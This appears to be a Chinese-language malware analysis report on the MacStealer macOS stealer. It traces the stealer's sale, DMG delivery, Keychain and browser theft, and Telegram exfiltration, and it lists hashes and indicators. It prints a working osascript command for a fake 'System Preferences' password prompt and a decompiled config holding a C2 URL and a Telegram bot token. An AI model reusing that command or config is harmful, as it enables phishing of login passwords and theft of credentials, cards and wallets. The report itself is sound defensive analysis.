# [事件] MacStealer借DMG载体弹出假System Preferences密码框窃取钥匙串回传Telegram

* **攻击类型**：密码框诱导（macOS `osascript` 伪造系统偏好设置口令框 + 钥匙串与浏览器凭据窃取）
* **活跃时间与地区**：2023 年 3 月起发现 · 面向全球 macOS 用户（兼容 macOS Catalina 10.15 及后续 Big Sur 11、Monterey 12、Ventura 13，支持 Intel 与 Apple Silicon M1/M2 处理器；在暗网论坛以每次构建 100 美元出售）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer`（Python 3.7 编写、PyInstaller 打包的未签名 64 位 Mach-O 可执行文件，经 `.dmg` 磁盘映像投递）
  * **核心披露样本**：`weed.dmg`（SHA-256: `9b17aee4c8a5c6e069fbb123578410c0a7f44b438a4c988be2b65ab4296cff5e`）、内含 Mach-O 主载荷 `weed.app/Contents/MacOS/weed`（SHA-256: `6a4f8b65a568a779801b72bce215036bea298e2c08ec54906bb3ebbe5c16c712`，`build_id`: `4D32B7B1B7529E17F6E138C7E4146E31`）
  * **关联同批扩展样本 SHA-256**（共 16 个）：`e51416f12f8c60e7593bef8b9fc55e04990aa047ad7e8abc22b511e7eb7586f6`、`1b5ef101ac0b3c0c98874546ec4277e6a926c36733ab824cece9212373559818`、`f14dd83e60b8ca6d52e667ed85adafa9b849df33e428b005b05b7c6732de526a`、`977cf1a74467e72b7fd9434bebd9e171a45b520ade960771b31f3bd5e9e4a5aa`、`5031aa79912fb23bcbe2209e015974fccb4b9e9334a9e8801833f07bd3a5ccfc`、`15d1afca780e2ea6ffec8c4862a3401e003b5e79ce5f9076b4eea4ab599bc4ce`、`821ecdae151ed78eb4792d40a7787127927900a763f3249b31f37d7b67b5e1e5`、`df71b5c99052b63de167f9c22b3cf6ded513ed6d1e1c74eff7af8cf9e4692714`、`1153fca0b395b3f219a6ec7ecfc33f522e7b8fc6676ecb1e40d1827f43ad22be`、`e01eec798a326a1e0beb767cdd0f185e19361871de82e23568042e9fc6128bb6`、`acef9f3f215335462e2e2e4bacbe6c52e48e764e7174fe46966e29902f6a1890`、`d61666b49ef700cbd59c744bf5fca2e850be55a52f415102cf3ea1c1c2db18d4`、`2abc380ad22c47db0035df1f0e6e00a7fabcb5d4afd913e2474478ea11ea6a63`、`7eed5a8f486aaba3948307f165a636df83857ab6cea21b8fd5e0ff758bb134b3`、`61f3cd0a7c8191745080aa7b2e0695c3a57327f1f226d9fc7a4be3cee14a2375`、`1b0684ab02071f8bb03967866596efcea92a48e49f8b1013a6301653f7687e74`
  * **C2 与回传通道**：Web C2 域名 `mac[.]cracked23[.]site`（IP: `89[.]116[.]236[.]26`，上传接口 `hxxp[:]//mac[.]cracked23[.]site/uploadLog`）；Telegram 公开测试频道 `hxxps[:]//t[.]me/macos_stealer_2023`（`bot_channel_id`: `-1001702526351`）及私人日志 Bot `hxxps[:]//t[.]me/macos_logsbot`（`bot_chat_id`: `1550714282`）
  * **关联本地同赛道 macOS 实样**：
    * `OSX.MacDefender`（`MacSecurity`，SHA-256: `feb61676d645b4a419f0e80d5313911e58362332a2f787937b8ff80300053992` · 样本总库 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/OSX.MacDefender_feb61676d645b4a4.bin`）
    * `OSX.SMSSend`（`AutoExtract` / `SMSSend`，SHA-256: `0e8269e425123e3b9a8c7adc94fa5ba5e60f934db3eb61f43eeebeb40ad21654` · 样本总库 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/OSX.SMSSend_0e8269e425123e3b.bin`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：地下黑产定制售卖与渠道分发

* **行为序列与强迫交互**：
  1. 2023 年 3 月初（暗网发帖日期标注 `02.03.2023`），威胁行为者在暗网俄语/英文论坛公开发布测试版 macOS 窃密木马 `MacStealer` 售卖帖，以每次构建 100 美元（`$100 / Build`）的价格向其他攻击者直接兜售编译好的 `.dmg` 镜像构建产物（暂不提供面板或生成器，买家的日志直接路由至其专属 Telegram Bot 与 Chat ID）。
  2. 买家（下游分发者）在暗网批量采购定制构建后，将其打包为 `.dmg` 磁盘映像（例如分析样本 `weed.dmg`），通过各类软件破解/社交分发渠道向全球 macOS 用户投放。
* **真实诱骗原话 / 界面文案**：

> **【暗网黑产售卖帖原话（Uptycs 披露截图）】**
> * `"Today I'm going to share our latest mini (yet) product - a MacOS Stealer."`（“今天我将分享我们最新推出的一款小型产品——一款 MacOS 窃密木马。”）
> * `"we're just selling BUILDS that you can use to infect MacOS Machines from Catalina (10.15) upwards (incl. Big Sur (11) , Monterey (12) & Ventura (13)."`（“我们目前仅售卖可直接用于感染 macOS Catalina 10.15 及以上系统（含 Big Sur 11、Monterey 12 与 Ventura 13）的成品构建。”）
> * `"For now, the logs are being sent to your own telegram bot, linked with your chat ID."`（“目前，窃取的日志将直接发送至关联你本人 Chat ID 的 Telegram 机器人。”）
> * `"Price: 100$ / Build"`（“价格：100 美元 / 每次构建”）

![阶段 1 实景（报告原图）：暗网论坛上威胁行为者发布的 MacStealer 售卖帖原文，列明浏览器密码、Cookie、信用卡、文档与 Base64 钥匙串窃取能力](../../../../assets/report_screenshots/p2_cred/www-uptycs-com-b16279d6e7_aa0ca5a8.png)

![阶段 1 实景（报告原图）：暗网论坛售卖帖下半部分，说明以 100 美元/构建的价格出售成品并将日志投递至买家 Telegram Bot](../../../../assets/report_screenshots/p2_cred/www-uptycs-com-b16279d6e7_b4f70d92.png)

#### 阶段 2：DMG 磁盘映像挂载与无签名载荷执行

* **行为序列与强迫交互**：
  1. 受害者下载并双击打开伪装的 `.dmg` 镜像文件（如 `weed.dmg`），挂载后运行其中封装的应用程序包（`weed.app/Contents/MacOS/weed`）。
  2. 该主程序为基于 Python 3.7（`PyInstaller` 打包）编译的未数字签名（Unsigned）64 位 `Mach-O` 可执行文件，内部配置表硬编码了 `build_id`、`app_name`、`api_url`、`popup_title`、`popup_text` 及 Telegram 凭证。
  3. 样本无系统持久化机制（不写入 LaunchAgents/LaunchDaemons），启动后立即在 `/var/folders/{name}/{randomname}/T/{randomname}/` 下创建临时目录并开始静默搜集常规文件与系统信息，同时准备触发假密码弹窗以突破 macOS 钥匙串与浏览器安全存储的口令保护。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：调用 `osascript` 弹出高仿 `System Preferences` 假密码框

* **行为序列与强迫交互**：
  1. 木马中的 `Keychain` 模块通过系统命令行工具 `osascript` 唤起一条带黄色系统警示图标（`with icon caution`）和隐藏密文输入框（`with hidden answer`）的原生 AppleScript 模态对话框。
  2. 该对话框故意将窗口标题伪装为 `System Preferences`（macOS 系统偏好设置），正文声称 macOS 需要访问系统偏好设置，诱导受害者误以为是正常的系统级鉴权提示，从而在密文输入框中键入本机登录开机密码并点击确认。
  3. **同赛道关联界面诱骗对照（基于本机实样静态证据）**：
     * **恐吓式假杀毒诱导（`OSX.MacDefender` / `feb61676`）**：无签名 Universal Fat Mach-O 假借 `MainWnd` / `Scanner` 系统扫描清理名义运行，调用 `NSAlert` 弹窗与 `NSWorkspace` 主动在浏览器拉起成人及医药恐吓站点（`hxxp://www[.]porn[.]com`、`hxxp://gay[.]porn[.]com`、`hxxp://buy-viagra-now[.]net`）制造“已中毒”恐慌，并将受害者导向 `hxxp://mac-defence[.]com`（`i.php` / `mac.php`）付费购买页。
     * **假加密归档解锁计费诱导（`OSX.SMSSend` / `0e8269e4`）**：13.2 MB 无签名三架构 Universal Fat Mach-O（工程路径 `/Users/user/Documents/ArchSMSv2/build/AutoExtract.build`）通过 `NSAlert(SynchronousSheet)`（`runModalSheetForWindow:` / `BE_beginSheetModalForWindow:`）以同步模态 Sheet 伪装加密压缩包自解压向导，结合 `ZipArchive` 带密码接口与内嵌 `WebKit`（`webView:windowScriptObjectAvailable:`）回连计费端点 `hxxp://zip-help[.]com/?archive=`。
* **真实诱骗原话 / 界面文案**：

> **【假系统偏好设置模态密码框（`osascript` 对话框原文）】**
> * 窗口标题：`"System Preferences"`（“系统偏好设置”）
> * 弹窗正文：`"MacOS wants to access the System Preferences"`（“MacOS 想要访问系统偏好设置”）

#### 阶段 4：钥匙串解密、浏览器凭据与文档打包回传及痕迹清理

* **行为序列与强迫交互**：
  1. 获取受害者输入的明文登录密码（`macpassword`）后，木马随即利用该口令访问并导出 macOS 钥匙串数据库（`login.keychain-db`，以 Base64 编码），并从中提取 Chrome 等浏览器的 `Safe Storage` 解密密钥（`get_safe_key`）。
  2. 利用获取的钥匙串解密密钥，遍历解密并导出 **Firefox、Google Chrome 与 Brave** 浏览器中的已保存密码（生成包含 `url, username, password` 的 CSV）、浏览器 Cookie、信用卡信息（`name, number, exp_month, exp_year, card_type`）以及浏览器加密货币钱包扩展数据。
  3. 遍历受害者磁盘目录，搜集 `.txt`、`.doc`、`.docx`、`.pdf`、`.xls`、`.xlsx`、`.ppt`、`.pptx`、`.jpg`、`.png`、`.csv`、`.bmp`、`.mp3`、`.zip`、`.rar`、`.py`、`.db` 共 17 类文件，连同 `general_info`、`keychain_passwords` 一并归集到 `/var/folders/{name}/{randomname}/T/{randomname}/files/`，压缩打包为 `{hostname}.zip`（受限于 `max_file_size`: `100000000` 字节）。
  4. 通过 Python `User-Agent` 向第一阶段 C2 服务器 `hxxp[:]//mac[.]cracked23[.]site/uploadLog` 发送 HTTP `POST` 请求上传压缩包，同时向公开 Telegram 频道 `@macos_stealer_2023` 发送受害主机元数据摘要（Build Name、IP、Country、Username、OS 及 Cookies/Keychain Passwords/Passwords/Credit Cards 统计计数），并由 C2 转发完整 `{hostname}.zip` 至攻击者私人 Telegram Bot `@macos_logsbot`。
  5. 回传完成后，木马执行本地清理操作，删除 `/var/folders/...` 下的暂存文件与生成的 ZIP 压缩包。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的额外话术（属后台静默窃密与外传阶段）。

![阶段 4 实景（报告原图）：MacStealer 全链路窃密与双层 C2 外传架构图（假密码框获取口令、收集文档/浏览器/钥匙串至临时目录、POST 回传 Web C2 与 Telegram 频道/机器人）](../../../../assets/report_screenshots/p2_cred/www-uptycs-com-b16279d6e7_74f3cb9b.png)

---

### 真实样本静态逆向与代码对抗特征

* **假密码框 `osascript` 调用命令（Uptycs 逆向提取）**：
  ```bash
  osascript -e display dialog "MacOS wants to access the System Preferences," with title "System Preferences" with icon caution default answer "" with hidden answer
  ```
* **PyInstaller 解包 `weed.pyc` 入口配置字典（Objective-See 经 `uncompyle6` 反编译还原）**：
  ```python
  # Embedded file name: weed.py (Python 3.7 bytecode)
  ___config__ = {
      'build_id': '4D32B7B1B7529E17F6E138C7E4146E31',
      'app_name': 'weed',
      'api_url': 'http://mac.cracked23.site',
      'popup_title': 'System Preferences',
      'popup_text': 'MacOS wants to access the System Preferences',
      'max_file_size': '100000000',
      'bot_token': '6056159172:AAEbi5hRzK-FCrLSs6JJH4cLjQMovTkPSX4',
      'bot_chat_id': '1550714282',
      'bot_channel_id': '-1001702526351'
  }
  from en_data import Main
  if __name__ == '__main__':
      main = Main(config=___config__)
      main.main()
  ```
* **模块化窃密调度核心（`/Users/amnesia/Desktop/garry-mac-stealer-script/en_data/__init__.py` 反编译片段）**：
  ```python
  from en_data.Extensions import Extensions
  from en_data.Wallets import Wallets
  from en_data.browser import Browsers
  from en_data.files import Files
  from en_data.general import General
  from en_data.keychain import Keychain
  from en_data.misc import Misc
  ```
  * 运行时先调用 `Files(max_file_size).create_temp_folder()` 与 `General().get_general_info()`，收集指定扩展名文档与杂项文件后，调用 `Keychain(config).keychain()` 弹窗获取 `macpassword` 并导出钥匙串；随后通过 `Keychain.get_safe_key()` 提取浏览器解密密钥，交由 `Browsers`、`Wallets`、`Extensions` 汇总生成 `browser_data/.../extensions/` 与 CSV 明文文件，最后打包调用 `upload_zip_file(api_url, zip_file_path, ...)` 上传。
* **Mach-O 二进制特征与依赖（Objective-See `file` / `otool` 实测）**：
  * 主程序 `/Volumes/weed/weed.app/Contents/MacOS/weed` 为未数字签名 `Mach-O 64-bit executable x86_64`，动态链接 `@executable_path/lib/Python`（Python 3.7.0）及 `/usr/lib/libSystem.B.dylib`。
* **本地关联实样静态字节特征**：
  * `OSX.MacDefender`（`feb61676d645b4a419f0e80d5313911e58362332a2f787937b8ff80300053992`）：311,588 字节无签名 Universal Fat Mach-O（`cafebabe`，x86_64/i386），含 ObjC 类与符号 `_OBJC_CLASS_$_NSAlert`、`_OBJC_CLASS_$_NSWorkspace`、`_LSSharedFileListInsertItemURL` / `_kLSSharedFileListSessionLoginItems`、`-[MainWnd scanSystemNotifyFromControlCenter]`、`-[MainWnd cleanupSystem]`、`-[Scanner SystemCleanedup]` 及明文 URL `hxxp://mac-defence[.]com`、`hxxp://www[.]porn[.]com`、`hxxp://gay[.]porn[.]com`、`hxxp://buy-viagra-now[.]net`、`hxxp://%@/mac[.]php%@`、`hxxp://%@/i[.]php%@`。
  * `OSX.SMSSend`（`0e8269e425123e3b9a8c7adc94fa5ba5e60f934db3eb61f43eeebeb40ad21654`）：13,208,680 字节无签名 3 架构 Universal Fat Mach-O（`cafebabe00000003`，x86_64/i386/ppc），含 `-[NSAlert(SynchronousSheet) BE_beginSheetModalForWindow:]`、`-[NSAlert(SynchronousSheet) runModalSheetForWindow:]`、`-[ZipArchive UnzipOpenFile:Password:]`、`_zipOpen` / `_zipOpenNewFileInZip3`、`webView:windowScriptObjectAvailable:`、链接 `WebKit` 框架及硬编码 `hxxp://zip-help[.]com/?archive=`、`hxxp://google[.]ru`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Uptycs: Unveiling MacStealer macOS Malware](https://www.uptycs.com/blog/threat-research-report-team/macstealer-command-and-control-c2-malware)
  * [Objective-See: The Mac Malware of 2023](https://objective-see.org/blog/blog_0x77.html)
* **真实下载样本**：
  * `OSX.MacDefender`（`MacSecurity` · 来源池: `ObjectiveSee_Local`）| 完整 SHA-256: `feb61676d645b4a419f0e80d5313911e58362332a2f787937b8ff80300053992` | 本地路径: `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/OSX.MacDefender_feb61676d645_MacDefender (MacProtector, MacSecurity).zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/OSX.MacDefender_feb61676d645b4a4.bin`
  * `OSX.SMSSend`（`SMSSend` · 来源池: `ObjectiveSee_Local`）| 完整 SHA-256: `0e8269e425123e3b9a8c7adc94fa5ba5e60f934db3eb61f43eeebeb40ad21654` | 本地路径: `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/OSX.SMSSend_0e8269e42512_SMSSend.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/OSX.SMSSend_0e8269e425123e3b.bin`
